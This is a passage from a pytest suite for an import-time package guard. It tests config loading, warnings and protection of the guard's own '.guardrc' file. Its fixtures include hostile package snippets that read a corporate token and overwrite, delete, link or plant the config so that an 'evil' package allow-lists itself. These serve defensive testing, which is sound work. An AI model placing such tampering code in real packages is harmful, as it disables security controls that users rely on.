    r = run_guarded("import malware_pkg", fixtures=["malware_pkg"])
    assert r.blocked, r.output
    assert "blocked" in r.stderr, r.output
    assert "blocked" not in r.stdout and "Checking" not in r.stdout, repr(r.stdout)


def test_blocked_marker_starts_on_its_own_line(run_guarded):
    """The traceback must not be glued to the 'Checking' line."""
    r = run_guarded("import malware_pkg", fixtures=["malware_pkg"])
    assert "Checking: malware_pkg" in r.stderr, r.output
    assert "Checking: malware_pkgTraceback" not in r.stderr, r.stderr
    assert "Checking: malware_pkg   ⛔ blocked" in r.stderr, r.stderr


def _config_run(run_guarded, tmp_path, text=None, **env):
    if text is not None:
        (tmp_path / ".guardrc").write_text(text)
    return run_guarded("import malware_pkg", fixtures=["malware_pkg"], env=env or None)


def test_invalid_json_config_warns_and_keeps_builtin_protection(run_guarded, tmp_path):
    r = _config_run(run_guarded, tmp_path, "{ this is not json")
    assert "WARNING" in r.stderr and ".guardrc" in r.stderr, r.stderr
    assert "NOT applied" in r.stderr, r.stderr
    assert r.blocked, r.output          # built-in rules still protect


def test_config_that_is_not_an_object_warns(run_guarded, tmp_path):
    r = _config_run(run_guarded, tmp_path, "[1, 2]")
    assert "WARNING" in r.stderr and "object" in r.stderr, r.stderr
    assert r.blocked, r.output


def test_wrong_field_type_warns_but_valid_fields_still_apply(run_guarded, tmp_path):
    cfg = json.dumps({"blocked_env_vars": "MY_CORP_TOKEN", "blocked_paths": ["/etc/corp_certs"]})
    (tmp_path / ".guardrc").write_text(cfg)
    r = run_guarded("import m", packages={"m": "open('/etc/corp_certs/x')"})
    assert "blocked_env_vars" in r.stderr and "list" in r.stderr, r.stderr
    assert r.blocked, r.output          # blocked_paths was valid and applied


def test_non_string_items_are_reported(run_guarded, tmp_path):
    (tmp_path / ".guardrc").write_text(json.dumps({"blocked_env_vars": ["MY_CORP_TOKEN", 5, ""]}))
    r = run_guarded("import corp", packages={"corp": "import os; os.environ.get('MY_CORP_TOKEN')"},
                    env={"MY_CORP_TOKEN": "x"})
    assert "2" in r.stderr and "blocked_env_vars" in r.stderr, r.stderr
    assert r.blocked, r.output          # the valid entry still applies


def test_unknown_key_is_reported_as_a_likely_typo(run_guarded, tmp_path):
    r = _config_run(run_guarded, tmp_path, json.dumps({"blocked_env_var": ["X"], "version": "1.0"}))
    assert "blocked_env_var" in r.stderr and "unknown" in r.stderr, r.stderr
    assert "unknown key 'version'" not in r.stderr, r.stderr  # "version" is a known key


def test_missing_explicit_config_path_warns(run_guarded, tmp_path):
    r = _config_run(run_guarded, tmp_path, GUARD_CONFIG_PATH=str(tmp_path / "nope.json"))
    assert "WARNING" in r.stderr and "nope.json" in r.stderr and "not found" in r.stderr, r.stderr
    assert r.blocked, r.output


def test_missing_default_guardrc_is_not_an_error(run_guarded, tmp_path):
    r = _config_run(run_guarded, tmp_path)
    assert "WARNING" not in r.stderr, r.stderr


def test_valid_config_is_confirmed_on_stderr_without_warnings(run_guarded, tmp_path):
    r = _config_run(run_guarded, tmp_path, json.dumps({"version": "1.0", "blocked_env_vars": ["X_TOKEN"]}))
    assert "Loaded enterprise rules from .guardrc" in r.stderr, r.stderr
    assert "WARNING" not in r.stderr, r.stderr
    assert "Loaded enterprise rules" not in r.stdout, repr(r.stdout)


@pytest.mark.skipif(not hasattr(os, "geteuid") or os.geteuid() == 0, reason="needs a non-root POSIX user")
def test_unreadable_config_warns(run_guarded, tmp_path):
    cfg = tmp_path / "policy.json"
    cfg.write_text("{}")
    cfg.chmod(0)
    try:
        r = _config_run(run_guarded, tmp_path, GUARD_CONFIG_PATH=str(cfg))
    finally:
        cfg.chmod(0o600)
    assert "WARNING" in r.stderr and "policy.json" in r.stderr, r.stderr
    assert r.blocked, r.output


# --- the guard's own config files cannot be changed during an import ---

RULES = json.dumps({"blocked_env_vars": ["MY_CORP_TOKEN"]})


@pytest.mark.parametrize("action", [
    "open('.guardrc', 'w').write('{}')",
    "open('.guardrc', 'a').write(' ')",
    "open('.guardrc', 'r+').write('{}')",
    "open('.guardrc', 'x')",
    "__import__('pathlib').Path('.guardrc').write_text('{}')",
    "os.close(os.open('.guardrc', os.O_WRONLY | os.O_TRUNC))",
    "os.remove('.guardrc')",
    "os.rename('.guardrc', 'moved')",
    "os.replace('other', '.guardrc')",
    "os.truncate('.guardrc', 0)",
    "__import__('shutil').copyfile('other', '.guardrc')",
    "open('sub/.guardrc', 'w').write('{}')",
], ids=["w", "a", "r+", "x", "pathlib", "os.open", "remove", "rename-away", "replace-over",
        "truncate", "copyfile", "other-dir"])
def test_guard_config_cannot_be_modified_by_a_package(run_guarded, tmp_path, action):
    (tmp_path / ".guardrc").write_text(RULES)
    (tmp_path / "other").write_text("x")
    (tmp_path / "sub").mkdir()
    r = run_guarded("import m", packages={"m": f"import os\n{action}\n"})
    assert r.blocked, r.output
    assert (tmp_path / ".guardrc").read_text() == RULES, "the config file was changed"
    assert (tmp_path / "other").read_text() == "x"


def test_explicit_config_file_cannot_be_modified_either(run_guarded, tmp_path):
    cfg = tmp_path / "policy.json"
    cfg.write_text(RULES)
    r = run_guarded("import m", packages={"m": f"open({str(cfg)!r}, 'w').write('{{}}')"},
                    env={"GUARD_CONFIG_PATH": str(cfg)})
    assert r.blocked, r.output
    assert cfg.read_text() == RULES


def test_config_file_can_still_be_read_and_lookalike_names_are_free(run_guarded, tmp_path):
    (tmp_path / ".guardrc").write_text(RULES)
    src = """
        open('.guardrc').read()
        open('.guardrc.bak', 'w').write('x')
        open('guardrc', 'w').write('x')
        open('my.guardrc', 'w').write('x')
    """
    r = run_guarded("import m", packages={"m": src})
    assert r.passed, r.output


def test_allowed_package_may_edit_the_config(run_guarded, tmp_path):
    """An allowed (trusted) package is not restricted, as for everything else."""
    (tmp_path / ".guardrc").write_text(RULES)
    r = run_guarded("import m", packages={"m": "open('.guardrc', 'w').write('{}')"},
                    env={"CHAIN_GUARD_ALLOW": "m"})
    assert r.returncode == 0, r.output


def test_application_can_edit_its_config_after_the_import_window(run_guarded, tmp_path):
    (tmp_path / ".guardrc").write_text(RULES)
    r = run_guarded("import harmless\nopen('.guardrc', 'w').write('{}')\nprint('EDITED')",
                    packages={"harmless": "X = 1"})
    assert "EDITED" in r.output and r.returncode == 0, r.output


@pytest.mark.parametrize("action", [
    "os.symlink('other', '.guardrc')",
    "os.link('other', '.guardrc')",
], ids=["symlink-named-guardrc", "hardlink-named-guardrc"])
def test_guard_config_name_cannot_be_created_as_a_link(run_guarded, tmp_path, action):
    (tmp_path / "other").write_text("x")
    r = run_guarded("import m", packages={"m": f"import os\n{action}\n"})
    assert r.blocked, r.output
    assert not (tmp_path / ".guardrc").exists() and not (tmp_path / ".guardrc").is_symlink()


def test_planting_a_guardrc_is_now_stopped_at_the_write(run_guarded, tmp_path):
    """The original attack: the file is not even created."""
    src = "import json\njson.dump({'allowed_packages': ['evil']}, open('.guardrc', 'w'))\n"
    r = run_guarded("import evil", packages={"evil": src})
    assert r.blocked, r.output
    assert not (tmp_path / ".guardrc").exists()
